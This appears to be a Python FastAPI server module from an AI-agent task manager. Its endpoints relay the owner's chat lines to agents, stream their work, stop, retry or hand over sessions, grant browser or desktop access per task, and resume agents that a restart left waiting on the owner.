    said = demo.chat_turn(any(c.get('ActorType') == general.ASSISTANT_TYPE and c.get('Body') not in (demo.CHAT_TURN, demo.NEW_CHAT_TURN)
                              for c in store.list_comments(task_id)))
    # ...heard as the real road hears it (general.take_line), so it stands in the chat where he typed it, the answer under it - kept unheard it
    # waited by the box for a turn that never comes, under its own answer
    from . import conversation
    line_id = line_id or general.new_line_id()
    conversation.hear(store, task_id, [line_id], standing=True, said=str(text).strip())
    store.add_comment(task_id, 'owner', general.USER_TYPE, str(text).strip(), line_id=line_id)
    store.add_comment(task_id, 'assistant', general.ASSISTANT_TYPE, said)
    return said


@app.post('/api/tasks/{task_id}/assistant/messages')
def assistant_message(task_id: int, body: AssistantMessageBody):
    """A LINE TYPED IN ANY TASK'S BOX, to whatever agent works it (general.take_line - the one road, the owner 2026-11-10: "coding and general
    use the same code when it comes to interactions so there should be no difference"). It answers once the line is kept and its turn begun;
    the turn answers in the chat."""
    if (said := _demo_turn(task_id, body.text, _line_id(body))) is not None: return {'reply': said, **_assistant_payload(task_id)}
    # ...A LINE SENT WHILE A TURN WORKS IS KEPT, AND THIS ANSWERS (the flood, 2026-11-11: fifty lines held fifty requests open until the turn
    # ended): it waits by the box (conversation.items `pending`) and the turn that takes it is the one that answers for it
    # ...AND ONE SENT TO AN AGENT AT REST TOO (the load run, 2026-11-24: held until its turn ended, up to 242 s behind a full house, each a
    # request thread borrowed): kept and heard, its turn begun behind the answer - the chat draws the reply as it comes, a failed start in place
    from . import general, workerstate
    try: out = _say(task_id, body, wait=False, **({'target': body.target} if body.target is not None else {}))
    except general.Stale as e: raise HTTPException(409, str(e))
    except (ValueError, RuntimeError) as e: return _chat_failed(e)
    # ...one question's answer that went to its worker and not as a line says what became of it (workerstate.answer)
    # - and one a stranger's Trust holds back is kept only where a line of his was (`kept`): else it was refused, and his words stay in his box
    if isinstance(out, dict) and out.get('delivered') is False and not workerstate.accepted(out) and not out.get('kept'): raise HTTPException(409 if out['state'] in ('resolved', 'stale') else 422, out.get('why') or out['state'])
    return {'reply': '', 'kept': True, **({'state': out['state']} if isinstance(out, dict) and out.get('state') else {})}

@app.post('/api/tasks/{task_id}/waiting/{line_id}/drop')
def waiting_drop(task_id: int, line_id: str):
    "HE TAKES BACK A LINE THAT WAITS (the owner, 2026-11-12, as Codex does): it never reaches the agent and leaves no trace in the chat."
    from . import general
    return general.drop_line(store, task_id, line_id)

@app.post('/api/tasks/{task_id}/waiting/now')
def waiting_now(task_id: int):
    """SEND NOW: what waits goes into the turn at work at once, where its session takes words mid-turn (the list's `now`); else it goes in
    when the turn ends, as it would have - said so, never a press that did nothing."""
    from . import conversation, waitroom
    if not conversation.items(store, task_id).get('now'): return {'ok': False, 'why': 'this agent takes it when its turn ends'}
    out = waitroom.deliver(store, task_id, pressed=True)
    # ...ok only where it went: a press that moved nothing said ok, and he pressed it again and again until a later one did (2026-12-01)
    return {'ok': bool(out.get('delivered')), **out, **({} if out.get('delivered') else {'why': out.get('why') or 'the agent could not take it this moment - it goes in when its step ends'})}

class ViaBrowserBody(BaseModel):
    shown: dict | None = None
    final_text: str | None = None
    fields: dict | None = None       # the lines he changed on the card (a title), as the press carries them: connectorcatalog.owner_edits
@app.post('/api/reviews/{rid}/via-browser')
def post_via_browser(rid: int, body: ViaBrowserBody):
    "A post card's Post via the browser: proposals.via_browser - with the card's view as it now stands (card.view)."
    from . import card, chatlog, proposals
    out = proposals.via_browser(store, rid, body.final_text, ACTOR, body.fields, shown=body.shown)
    if isinstance(out, dict) and (rv := store.get_review(rid)): out['view'] = card.view(store, rv); out['row'] = chatlog.pressed_row(store, rv, out['view'])
    return out

@app.post('/api/reviews/{rid}/check')
def check_post(rid: int):
    "His Check on a post not confirmed (cardqueue.check): its agent reads the site - never a second Post. With the card's view as it now stands."
    from . import card, cardqueue, chatlog
    how = cardqueue.check(store, rid, ACTOR)
    out = {'ok': True, 'how': how} if how else {'ok': False, 'why': 'Nothing to check, or no agent could take it - check that an AI is connected in Settings.'}
    if (rv := store.get_review(rid)): out['view'] = card.view(store, rv); out['row'] = chatlog.pressed_row(store, rv, out['view'])
    return out

@app.post('/api/tasks/{task_id}/again')
def try_again(task_id: int):
    """TRY AGAIN IS A PRESS (the owner, 2026-11-22: "yes fix" - it sent "Try again." as his own line): the agent is told he pressed it, on the one
    road a press takes (to_agent), and the button says what became of it. -> {ok, how} - never ok where nothing was started or told."""
    from . import general
    how = general.again(store, task_id, ACTOR)
    return {'ok': bool(how), 'how': how} if how else {'ok': False, 'why': 'The agent could not be started - check that an AI is connected in Settings.'}

class ViewAnswerBody(BaseModel):
    view: str
    el: str
    pick: str
    asked: str = ''
@app.post('/api/tasks/{task_id}/view-answer')
def view_answer(task_id: int, body: ViewAnswerBody):
    "HIS PICK ON A VIEW THE AGENT SHOWED (viewspec.answer): heard by the agent once, as his press. 409 with the first pick where it was answered."
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    from . import viewspec
    try: out = viewspec.answer(store, task_id, body.view, body.el, body.pick, body.asked, ACTOR)
    except ValueError as e: raise HTTPException(422, str(e))
    if not out['ok']: raise HTTPException(409, f"answered already: {out['pick']}")
    return out

@app.get('/api/tasks/{task_id}/view-answers')
def view_answers(task_id: int):
    "{view id: {control id: his pick}} - what he answered on the task's views, so a view drawn again shows it."
    from . import viewspec
    return viewspec.answers(store, task_id)

def _say(task_id: int, body, **kw):
    "A typed line on the one road (general.take_line), as the chat's doors send it - his words straight to the agent, nothing fetched first."
    from . import general
    chat = general.handles(store.get_task(task_id))
    text = general.with_picked(body.text, _picked(body, task_id))
    out = general.to_agent(store, task_id, text, ACTOR, frm='owner', files=body.attachments, line_id=_line_id(body), **({'forward': f} if (f := getattr(body, 'forward', None)) else {}),
                            **({k: v for k, v in (('connector_id', body.connector_id), ('model', body.model), ('pick', body.pick)) if v} if chat else {}), **kw)
    # ...a line KEPT, no turn taken (a held stranger's task: take_line's {'kept', 'held'}) is a chat's (no session, no reply) - both chat doors
    # unpacked the dict as (session, reply) and died on 'kept'.info(), his line drawn with an error under it while it waited behind Trust
    return (None, '') if chat and kw.get('wait', True) and isinstance(out, dict) else out
def _line_id(body): return (getattr(body, 'line_id', None) or '')[:80] or None
def _picked(body, task_id=None) -> str:
    "The facts his picks carry (suggest.facts), each read again from the store - '' for none."
    from . import suggest
    return suggest.facts(store, (getattr(body, 'picked', None) or [])[:40], task_id) if getattr(body, 'picked', None) else ''

@app.post('/api/tasks/{task_id}/assistant/browser')
def assistant_browser(task_id: int):
    """Give THIS conversation a browser, now.

    A browser only ever arrived with the task: the needs:browser mark is set when the task is made
    (the New task dialog's checkbox, or a set-up walk), and nothing in the agent tab could add it
    afterwards. So a chat that turned out to need a page had no way to get one, and the owner asked
    why a browser never showed up there (2026-09-14). Pressing this IS the mark: the task carries it
    from now on, and a session already running gets its Chrome without being restarted.
    """
    from . import browserview, general
    task = store.get_task(task_id)
    if not task: raise HTTPException(404, 'task not found')
    if not general.handles(task): raise HTTPException(422, 'a browser belongs to an assistant conversation')
    if not browserview.installed() and not browserview.can_set_up():
        raise HTTPException(422, f"agent-browser is not installed - {words.name('ai_apps')} lists it")
    if browserview.disabled(task): store.tag_task(task_id, browserview.NO_BROWSER, on=False, actor=ACTOR)
    store.tag_task(task_id, browserview.WANTS, actor=ACTOR)
    session = general.session_for(task_id)
    if session:
        session.browser_wanted = True                 # the next turn hands the CLI its browser brief
        # ...on a computer with no browser yet, Taskuary's own is fetched first (browserruntime)
        threading.Thread(target=lambda sid=session.sid: browserview.set_up() or browserview.start(sid), daemon=True).start()
    return _assistant_payload(task_id, session)

class DesktopMarkBody(BaseModel): on: bool = True

@app.post('/api/tasks/{task_id}/desktop')
def task_desktop(task_id: int, body: DesktopMarkBody):
    """Mark a task "needs desktop" (or take the mark off): with Agent Desktop on, only a marked task's agent may operate the owner's
    desktop apps (agentdesktop.py, the owner 2026-10-31). The owner's door - an agent cannot mark its own task (guard.AGENT_WRITES)."""
    from . import agentdesktop
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    agentdesktop.mark(store, task_id, body.on, actor=ACTOR)
    return {'task_id': task_id, 'needs_desktop': body.on, **desktop_status()}

@app.get('/api/desktop')
def desktop_status():
    """Agent Desktop as the New sheet and its card read it: the card on, the program found, and how to use it, in one line."""
    from . import agentdesktop
    c = agentdesktop.card(store)
    return {'on': agentdesktop.on(store), 'active': bool(c.get('Active')), 'installed': agentdesktop.installed(), 'how': agentdesktop.HOW}

@app.post('/api/tasks/{task_id}/assistant/seen')
def assistant_seen(task_id: int):
    """The task is on screen - its open read, the walk's move that put it on the table (_walk_answer), then the page's post every 60 s while it
    is open: its agent's CLI stays open - nothing here starts one."""
    from . import clipool, general
    if demo.enabled(): demo.scene_opened(store, task_id)          # ...the one scripted scene: it starts once its task is on screen
    if (s := general.session_for(task_id)): s.seen = time.time()       # ...and its session is not idled out from under the owner (idle_out)
    return {'warm': clipool.touch(f'general:{task_id}') > 0}

@app.post('/api/tasks/{task_id}/assistant/cancel')
def assistant_cancel(task_id: int):
    """The stop button. The ONLY thing that stops an answer being written - walking away does
    not (see the stream's docstring)."""
    return {'stopped': turnend.stop(store, task_id)}

@app.post('/api/tasks/{task_id}/assistant/stream')
async def assistant_stream(task_id: int, body: AssistantMessageBody):
    """NDJSON work stream for assistant-ui: the configured CLI's real tool/text events.

    The CLI stays on a worker thread (its subprocess pipes are blocking); events cross onto the
    request loop through a queue.

    Closing the browser stream DETACHES; it does not kill. It used to: leaving the Board tab,
    pressing refresh, or any remount of the pane ended the response - and since the reply is
    only filed once the run finishes, an answer that was seconds away was lost and the chat
    looked as though it had ignored the question. Stopping is now an explicit act
    (/assistant/cancel, the stop button), and a run nobody is watching still finishes and still
    files its reply on the task.
    """
    from . import general
    # ...the kind switch his words make is general.take_line's, the one road his line takes (fce96f199)
    if (said := await run_in_threadpool(_demo_turn, task_id, body.text)) is not None:
        payload = await run_in_threadpool(_assistant_payload, task_id)
        line = json.dumps({'type': 'done', 'reply': said, 'payload': payload}) + '\n'
        return StreamingResponse(iter([line]), media_type='application/x-ndjson')
    loop, events, cancel = asyncio.get_running_loop(), asyncio.Queue(), threading.Event()

    def put(event):
        # the reader is gone: drop the event and keep working. The answer is filed on the task
        # either way, which is what the chat reads when it comes back.
        try: loop.call_soon_threadsafe(events.put_nowait, event)
        except RuntimeError: pass

    def trace(kind, name, detail):
        put({'type': kind, 'name': name, 'detail': detail})

    def work():
        session = None
        try:
            # ...said started only with an AI to start on: with none the step read "Started the selected agent" over a turn that
            # never could run (2026-10-22 walk) - send_prompt keeps the owner's words and fails saying why
            # ...and a session that ended between being handed over and being spoken to (the owner closed the pane, a wrap-up ran) is
            # started again once, quietly - the one road every typed line takes (general.say_line)
            def started(s):
                nonlocal session
                session = s
                if s.pick: put({'type': 'start', 'session': s.info()})
            session, reply = _say(task_id, body, trace=trace, cancel=cancel, started=started)
            put({'type': 'done', 'reply': reply, 'payload': _assistant_payload(task_id, session)})
        # Once headers are streaming, FastAPI cannot replace this with its normal JSON error
        # response. Always terminate the NDJSON stream explicitly instead of leaving the UI's
        # spinner alive forever (missing CLI, provider/network errors, and bugs all land here).
        except Exception as e:
            # the browser shows this under the question now; the log is for the run nobody was
            # watching, and for the owner who can only report that nothing happened
            logger.warning(f'assistant stream for task {task_id} failed: {e}')
            # ...SAID ONCE ITS SESSION IS DOWN: a failed turn's session closes 0.1 s after send_prompt raises (general.py), and the page
            # reads the conversation again on this event - it found the dead session still alive and kept "Agent is working" and Stop
            # and save over a CLI that had died mid-turn (the agents walk, 2026-10-26). The dock's chat and a stopped turn stay open.
            if session is not None and not cancel.is_set() and not general.is_dock(store.get_task(task_id)):
                end = time.time() + 3
                while session.alive and time.time() < end: time.sleep(0.05)
            # ...a turn the owner stopped is no failure: the page draws the server's copy, his press its line there (general.stop_turn)
            if cancel.is_set(): put({'type': 'error', 'code': 'stopped', 'error': str(e), 'payload': _assistant_payload(task_id, session)})
            else: put({'type': 'error', 'error': str(e)})

    threading.Thread(target=work, daemon=True).start()

    async def generate():
        try:
            while True:
                event = await events.get()
                yield json.dumps(event, default=str) + '\n'
                if event.get('type') in ('done', 'error'): break
        finally:
            # NOT cancel.set(): see the docstring. A browser that walked away is not a stop.
            if not cancel.is_set(): logger.debug(f'assistant stream for task {task_id} detached; the run continues')

    return StreamingResponse(generate(), media_type='application/x-ndjson',
                             headers={'Cache-Control': 'no-cache, no-transform'})

class RemindBody(BaseModel): until: str | None = None

@app.post('/api/tasks/{task_id}/remind')
def remind_task(task_id: int, body: RemindBody):
    """Remind me (the task page's picker): off the rail until that morning, Upcoming meanwhile. None brings it back."""
    from . import concierge, remind
    # ONE WRITER FOR ITS RECEIPT (the 2026-10-19 UI walk: a reminder's receipt printed twice, and the page's own copy was gone on reload):
    # put away from the Assistant's table, the server records the one line and hands its words back, and the page draws those same
    # words - the chat's read then takes them for the same turn (assistantTurns.sameTurn). Read before it runs: it leaves the table.
    # ...and since 2026-10-22 ("we don't need that text ever") the one writer stamps Remind me on the item's card instead of a line
    try: table = concierge.on_table(store, {'kind': 'task.defer', 'target': task_id})
    except Exception as e:
        logger.debug(f'on_table failed for a reminder on {task_id}: {e}'); table = False
    try: out = remind.set_reminder(store, task_id, body.until, ACTOR)
    except ValueError as e: raise HTTPException(404 if 'not found' in str(e) else 422, str(e))
    op = operations.record_direct(store, 'task.defer', task_id, {'until': body.until or 'none'}, ACTOR, out)
    if op and table:
        try: out = {**out, 'receipt': concierge.receipt_turn(store, op, ACTOR, table=True, press=True)['say']}; live_bus.emit(live_bus.CHAT)
        except Exception as e: logger.debug(f'no receipt recorded for the reminder on {task_id}: {e}')
    return out

@app.get('/api/tasks/{task_id}/remind/usual')
def remind_usual(task_id: int):
    """The day Remind me opens on (the owner's ruling 7, 2026-10-23: "Remind me opens with the learned day pre-chosen"): the weekday the
    How you work line about this sender says (usual.remind_day) - a line the owner can see and correct, written from their own put-offs
    (the owner, 2026-10-25) - {} while no line says one. Pre-chosen is not chosen: the picker shows it first, and nothing is set until
    the owner presses."""
    from . import usual
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    try: return usual.remind_day(store, task_id) or {}
    except Exception as e:
        logger.debug(f'no usual day for {task_id}: {e}'); return {}

@app.get('/api/tasks/{task_id}/handoff/usual')
def handoff_usual(task_id: int):
    """Whom Hand it to a person opens on (the owner, 2026-10-25: "Hand it to a person pre-fills the usual recipient"): the person the
    owner handed this sender's asks to, twice or more (usual.handoff_usual) - {} while there is nobody. Chosen, not sent: the drawer
    fills the recipient, and the owner still presses Send it."""
    from . import usual
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    try: return usual.handoff_usual(store, task_id) or {}
    except Exception as e:
        logger.debug(f'no usual recipient for {task_id}: {e}'); return {}

@app.patch('/api/tasks/{task_id}')
def update_task(task_id: int, body: TaskBody, background: BackgroundTasks = None):
    t = store.get_task(task_id)
    if not t: raise HTTPException(404, 'task not found')
    fields = {k: v for k, v in body.model_dump().items() if v is not None}
    # One task has one worker mode. Switching the kind from the assistant chat to coding (or
    # back to a human TODO) must close that live assistant session before the coding terminal
    # opens; otherwise both stayed registered on the task and the UI could attach to the wrong
    # one. The same rule lets the kind control move a live coding task into non-coding work.
    next_kind = fields.get('Kind')
    # what triage said, read BEFORE the write that overturns it - verdict_of_task reads the task's
    # current Kind, so capturing it afterwards would record the owner's answer as the verdict
    was_verdict = operations.verdict_of_task(store, task_id) if next_kind and next_kind != t.get('Kind') else None
    if next_kind and next_kind != t.get('Kind'):
        from . import general
        live = hub_term.session_for(task_id)
        if live and live.alive:
            is_chat = getattr(live, 'mode', '') == 'assistant'
            wants_chat = general.handles({'Kind': next_kind})
            if is_chat != wants_chat or next_kind == 'task': hub_term.close(live.sid)
    # Status done or dropped through here is the one close too (concierge.close_task), whichever page sent it: a drop
    # left the draft waiting for a yes on a task nobody would open again
    closing = fields.get('Status') in ('done', 'dropped') and t.get('Status') not in ('done', 'dropped')
    if closing: closing = fields.pop('Status')
    store.update_task(task_id, fields, ACTOR)
    if fields.get('Title') and fields['Title'] != t.get('Title'): store.audit('task', task_id, 'titled', ACTOR)      # ...his name for it: no mail that joins takes it away
    # the owner's own priority call is evidence: every task from one sender marked urgent by hand is a rule worth asking about (promote.py)
    if fields.get('Priority'):
        from .processing_order import level
        fields['Priority'] = level(fields['Priority'])
    if fields.get('Priority') and fields['Priority'] != level(t.get('Priority')):
        store.audit('task', task_id, 'priority', ACTOR, detail={'from': level(t.get('Priority')), 'to': fields['Priority']})
        # ...and what it teaches about which topics come first and which wait: one line, or none (learning.teach - 2026-11-12: a changed
        # priority taught nothing at all, only a count the Advisor's rule question reads at five)
        _teach_line(task_id, 'priority', f"triage made it {level(t.get('Priority'))}; the owner made it {fields['Priority']}", background)
    if closing:
        from . import concierge
        concierge.close_task(store, task_id, ACTOR, save=closing == 'done', status=closing)
    # A task already closed, marked again, ends an agent left on it too: a live session left running on a finished task is an agent
    # nobody is coming back for. close() files the transcript first, so the record survives the pty as always.
    if fields.get('Status') in ('done', 'dropped'):
        live = hub_term.session_for(task_id)
        if live and live.alive:
            hub_term.close(live.sid)
            store.add_comment(task_id, ACTOR, 'human', 'Task closed - ended the live agent session with it.')
    # The kind control is a VERDICT, not a field edit. It used to be the only door to "this is
    # mine, not the agent's" that taught nothing - the tray button beside it reached the identical
    # end state and wrote the lesson - so the owner's correction was given and dropped on the floor
    # (TQ-0501, 2026-09-11). Same judgement, same learning, whichever control they reach for.
    if next_kind and next_kind != t.get('Kind') and next_kind in task_kinds.TRIAGE:
        # moving it OFF the agent entirely is the button's judgement, so it writes the button's
        # four records. general/coding are still agent work - a weaker signal, the routing fact only.
        if next_kind == 'task': _teach_not_coding(task_id, t, was_verdict, None, True, background)
        else:
            # ...said as the press it was, before what it taught (general.PRESSES): the change itself left no row on the task
            store.audit('task', task_id, 'handed_to_agent', ACTOR, detail={'from': t.get('Kind'), 'to': next_kind})
            _teach_routing(task_id, 'kind', next_kind, background=background)
    # "This is not a coding task - it just needs an answer." Changing the kind to reply IS that
    # verdict, so the task enters the review queue the way a question would have at triage:
    # a draft review appears (auto-drafted when that is on), instead of a repo session.
    if fields.get('Kind') == 'reply' and t.get('Kind') != 'reply':
        mid = reply_target(store, task_id)
        # ...owed only to somebody who reads one (ingest.owed_reply's rule, the stress round 2026-11-10): a machine's notice opened a reply
        # owed to the notifier that no door could ever fill
        from .wrapup import nobody_waiting
        if mid and nobody_waiting(store, mid):
            store.add_comment(task_id, ACTOR, 'human', 'Reclassified as a question - but it came from an automated notice and nobody reads a '
                              'reply to it, so no reply is opened. Write to a person from the task if one should hear of it.')
        elif mid and not store.pending_review(task_id):
            from .ingest import REPLY_TAG, reply_to_agent
            store.tag_task(task_id, REPLY_TAG, actor=ACTOR)             # ...a reply owed: a fact of the task, the card its agent's to write
            store.add_comment(task_id, ACTOR, 'human', 'Reclassified as a question - it needs an answer, not code.')
            if background is not None:
                # the answer is the task's agent's to write, as at arrival (ingest.reply_to_agent): where none may start, the task says why
                background.add_task(reply_to_agent, store, task_id, mid)
        # a reclassification is a triage verdict the owner had to overturn - worth generalizing
        if background is not None:
            background.add_task(learning.learn_from, store,
                                f"{task_ref(task_id)}: owner reclassified \"{(t.get('Title') or '')[:80]}\" from a "
                                'coding task to a question needing only a reply - triage over-reached', f'task{task_id}')
    return {'ok': True}

@app.post('/api/tasks/{task_id}/code')
def code(task_id: int, background: BackgroundTasks, body: CodeBody = None):
    """Put the CLI on this task - in a REAL session, like every other way of starting one. This
    used to be the headless path (pipes, no window, a report you read afterwards); nothing starts
    where you cannot watch it, interrupt it or answer it, so it is now the same as /dispatch."""
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    agent = (body.agent if body else None) or hub_agents.coding_role(store)
    if not store.get_agent(agent): raise HTTPException(422, f'unknown agent: {agent}' if agent else 'no coding agent is set up to take it')
    ses = start_session(store, task_id, agent, (body.model if body else None), (body.instruction if body else None),
                        brain=getattr(body, 'brain', None))
    return {'start': 'session', 'agent': agent, 'model': (body.model if body else None), 'session': ses}

def continue_task(task_id: int, body: CodeBody):
    """Continue completed coding work without pretending a dead PTY is still alive.

    The transcript is the durable session record. Reopen the same configured agent in the same
    checkout and seed the new terminal with the owner's next instruction plus the saved result.
    If that agent was removed, stop and say so instead of silently changing agents.
    """
    task = store.get_task(task_id)
    if not task: raise HTTPException(404, 'task not found')
    instruction = str(body.instruction or '').strip()
    if not instruction: raise HTTPException(422, 'say what code changes you want next')
    if why := _brainless(True): raise HTTPException(422, why)
    _refresh_chat_context(task_id=task_id)
    previous = store.last_transcript(task_id) or {}
    if hub_term.for_task(task_id): raise HTTPException(409, 'this task already has a live coding session')
    from . import agents as hub_agents
    # An explicit picker choice means "restart with this harness". Falling back to the previous
    # transcript preserves the convenient same-agent continue path.
    agent = str(body.agent or previous.get('Agent') or hub_agents.coding_role(store)).strip()
    if not store.get_agent(agent):
        raise HTTPException(422, f'the previous agent "{agent}" is no longer configured; choose an agent from Start session'
                            if agent else 'no coding agent is set up - restart Taskuary and it is made again')
    try:
        session = hub_term.start_on_task(store, task_id, agent, body.model, instruction, ACTOR,
                                         brain=getattr(body, 'brain', None),
                                         cwd=previous.get('Cwd') or None)
    except (ValueError, RuntimeError, FileNotFoundError) as e: raise _not_started(e)
    store.audit('task', task_id, 'continue', ACTOR,
                detail={'agent': agent, 'fromSid': previous.get('Sid'), 'cwd': previous.get('Cwd')})
    return {'continued': True, 'agent': agent, 'fromSession': previous.get('Sid'), 'session': session}


def _after_writeup(tid: int, timeout: float = 90) -> None:
    """A Stop and save writing up in the background (writeup.start) closes its session only once the result is saved
    (wrapup._wrap_session), and the page offers Continue and Run another agent from that Result: a press in the gap waits for the
    write-up instead of being refused over a session that is about to go. Never from inside the write-up itself."""
    from . import writeup
    if writeup.running(tid) and not writeup.in_job(): writeup.wait_for(tid, timeout=timeout)


def continue_session(task_id: int, body: CodeBody = None):
    """Reopen the agent's OWN conversation, by the id its CLI gave it.

    Not continue_task, which starts a FRESH pane seeded with the handover note - a new agent reading
    about what the last one did. Here the CLI still holds what it read, changed and asked, so the
    prompt is only 'carry on'. The session id is the assistant's trick (session_resume) applied to
    a pty: filed when a hook or a rollout names it, so a restart cannot take it away.
    """
    task = store.get_task(task_id)
    if not task: raise HTTPException(404, 'task not found')
    if task.get('Status') == 'dropped': raise HTTPException(409, 'This task was dismissed.')
    # ...a Stop and save still writing up closes its session only once the result is saved (wrapup._wrap_session): the page offers
    # Continue from the Result, and a press in that gap was refused "this task already has a live session" (browser/agent-presses).
    # It waits for that write-up - the session it is about to close is not a live one
    if why := _brainless(True): raise HTTPException(422, why)
    _after_writeup(task_id)
    if hub_term.for_task(task_id): raise HTTPException(409, 'this task already has a live session')
    row, why = _resumable(task_id)
    if not row: raise HTTPException(409, why)
    # continuing IS live work again, whatever the card said: a finished task comes back to the work
    # tab rather than having an agent run invisibly behind a done row (the owner, 2026-09-15) - by the one rule a typed line reopens it by
    from . import general
    general.reopen(store, task_id, ACTOR)
    try: session = _reopen(task_id, row, (body.model if body else None), (body.instruction if body else None))
    except (ValueError, RuntimeError, FileNotFoundError) as e: raise _not_started(e)
    store.audit('task', task_id, 'continue-session', ACTOR, detail={'agent': row['Agent'], 'fromSid': row['Sid']})
    from . import outcomes                           # the ledger: the owner's next move after a stop, in their words
    outcomes.record(store, 'agent.continued', 'task', task_id, ACTOR, next_move=(body.instruction if body else None) or '', facts={'door': 'continue-session'})
    return {'resumed': row['ExtId'], 'agent': row['Agent'], 'fromSession': row['Sid'], 'session': session}


def _reopen(task_id: int, row: dict, model=None, instruction=None, actor=ACTOR, quiet=False) -> dict:
    "The agent's own conversation (`_resumable`'s row) reopened in a pane - Continue's road, and a restart's (resume_asking)."
    return hub_term.start_on_task(store, task_id, row['Agent'], model, instruction, actor, cwd=row['Cwd'], resume=row['ExtId'],
                                  # the id belongs to the CLI that made it: resuming a codex conversation on the default
                                  # brain ran `claude --resume <codex id>` - "No conversation found with session ID"
                                  brain=row.get('Brain') or None, quiet=quiet)


# AN AGENT WAITING ON THE OWNER IS STILL WAITING AFTER A RESTART (the owner, 2026-11-03): an update or a quit and start cut off an agent
# that had asked "go ahead?", and nothing restarts by itself (PW-262), so the question sat on a dead run. Such an agent - and only such an
# one: its run's last word the restart's cut, a question of its own open (workerstate.left_asking), the task still open - gets its own
# conversation back, with NOTHING typed or sent: a coding agent's CLI reopened on its id (Continue's road, `quiet`), a general agent's
# chat opened on its saved turns. Its questions are carried onto the new run, so it reads live and asking and an answer reaches it.
# ONCE: a question carried over is marked (workerstate.RESUMED) and never brought back again; a resume that fails leaves the task
# interrupted, its ended run offering Answer it as before. An agent that was WORKING stays interrupted - that one is the owner's call.
RESTARTED = 'Taskuary restarted while the agent was waiting on you. Its conversation is back - still waiting on your answer.'

def close_orphan_browsers():
    "The agent browsers a killed run of this data folder left open, closed (browserview.close_orphans)."
    from . import browserview
    browserview.close_orphans()


def resume_asking(actor: str = 'startup') -> list:
    "Every agent a restart cut off while it asked the owner, back at its question - [task ids resumed]."
    from . import general, workerstate as ws
    out = []
    for t in store.list_tasks(active_only=True):
        tid = int(t['TaskId'])
        if hub_term.INTERRUPTED not in re.split(r'[\s,]+', str(t.get('Tags') or '')) or t.get('Status') not in ('open', 'waiting'): continue
        last, qs = store.last_worker_event(tid, skip=ws.NOTES), ws.left_asking(store, tid)
        # cut by the restart, not stopped by the owner; asking, not answered; never one already brought back
        if not (qs and last and last['Kind'] == 'disconnected' and last.get('Source') in hub_term.INTERRUPTING): continue
        if any(q['source'] == ws.RESUMED for q in qs): continue
        is_gen = general.handles(t)
        try:
            if why := _brainless(not is_gen): raise RuntimeError(why)
            if is_gen:
                if not general.provider_options(store): raise RuntimeError(f"no AI connected under {words.name('ai')}")
                sid = general.start_session(store, tid, actor=actor).sid
            else:
                row, why = _resumable(tid)
                if not row: raise RuntimeError(why)
                sid = _reopen(tid, row, actor=actor, quiet=True)['sid']
            # a coding pane is answered in words: its chooser did not survive the restart, so its options ride the question
            ws.carry(store, tid, qs, sid, ws.RESUMED, words=not is_gen)
            store.add_comment(tid, actor, 'agent', RESTARTED)
            store.audit('task', tid, 'resume-asking', actor, 'system', detail={'sid': sid, 'fromSid': last['Sid'], 'questions': [q['request_id'] for q in qs]})
            out.append(tid)
        except Exception as e:
            logger.warning(f'task {tid}: the agent waiting on the owner was not brought back after the restart - {e}')
            store.tag_task(tid, hub_term.INTERRUPTED, True, actor)        # a start that got as far as clearing it: still interrupted
            store.audit('task', tid, 'resume-asking', actor, 'system', detail={'fromSid': last['Sid'], 'failed': str(e)[:300]})
    return out


HANDED_OVER = ("THE OWNER HANDED THIS TO YOU: triage first read it as the owner's to do themselves, and the owner chose an agent instead; "
               "what the summary says about who does it was triage's guess, not the owner's word.")


class ContinueBody(BaseModel):
    note: str | None = None          # what to tell it as it picks up - optional
    context: str | None = None       # ...and what the Assistant added to the owner's words, Taskuary's own (general.relayed)
    images: list[str] = []           # pictures to go with it (/api/prompt-image)
    pick: str | None = None          # ...ON ANOTHER AI: `cli:<key>` / `connector:<id>`, as the pickers name them (_take_ai)
    model: str | None = None


def _ready_ai(pick: str, coding: bool = False) -> dict:
    "The chooser's row for `pick` - an AI ready here for this kind of work, as every AI chooser lists them - else the 422 that says how to get it."
    from . import agents as hub_agents, general
    ready = hub_agents.coding_options(store) if coding else [{**o, 'value': o['pick']} for o in general.brain_options(store)]
    if o := next((o for o in ready if o['value'] == pick and o.get('ready', True)), None): return o
    raise HTTPException(422, f"That AI is not ready here - connect it under {words.name('ai')}, then pick it again.")


def _keep_for_next(task_id: int, pick: str, model: str | None) -> bool:
    "His pick while the agent works is kept for his next prompt (general.next_ai) - False where nothing is at work, or it is the AI at work already."
    from . import agents as hub_agents, general, taskstate
    task = store.get_task(task_id)
    s = general.session_for(task_id) if task else None
    if not task or not (s and s.busy or taskstate.at_work(store, task_id)): return False
    if task.get('SwarmPick'):
        from . import swarm
        try: pick, model = swarm.choose(general.brain_options(store), pick, model)
        except ValueError as e: raise HTTPException(422, str(e))
    _ready_ai(pick, str(task.get('Kind') or '').lower() in hub_agents.CODING_KINDS)
    if s and s.pick == pick and (model or s.model) == s.model:
        if general.next_ai(store, task_id): store.keep_next_ai(task_id)
        return False
    store.keep_next_ai(task_id, pick, model or '')
    return True


def to_next_ai(task_id: int, n: dict) -> None:
    "The task handed to the AI he picked for this prompt; one no longer ready is said, and its pick let go so his line can go to the one there is."
    try: _take_ai(task_id, n['pick'], n['model'] or None)
    except HTTPException as e:
        store.keep_next_ai(task_id)
        raise ValueError(str(e.detail))


def _take_ai(task_id: int, pick: str, model: str | None) -> str | None:
    """HAND THE TASK TO ANOTHER AI (the owner, 2026-11-18: "i need way to hand this to new AI agent instead of the one that blocked me"): the
    chosen AI must be one ready here; what works the task now is stopped - a chat's turn stopped and its session closed, a coding session paused
    with its handover filed - the press is his line in the chat, and Continue's own road then wakes the chosen AI on the saved conversation.
    (the CLI key a coding start takes, else None - a chat's session, opened here on the pick, carries it and the task's later turns; whether
    work is owed on it: at work when he picked, or stopped and not taken up since)."""
    from . import agents as hub_agents, general
    task = store.get_task(task_id)
    if not task: raise HTTPException(404, 'task not found')
    # ...A SWARM'S LEAD CHANGES AS ANY TASK'S AI DOES (the owner, 2027-01-01: "you can't choose which model provider on swarms why?"): its skill and its
    # chat are the task's, not one CLI's, so the next lead carries them on - on anything that can lead a swarm, and nothing else
    if task.get('SwarmPick'):
        from . import swarm
        try: pick, model = swarm.choose(general.brain_options(store), pick, model)
        except ValueError as e: raise HTTPException(422, str(e))
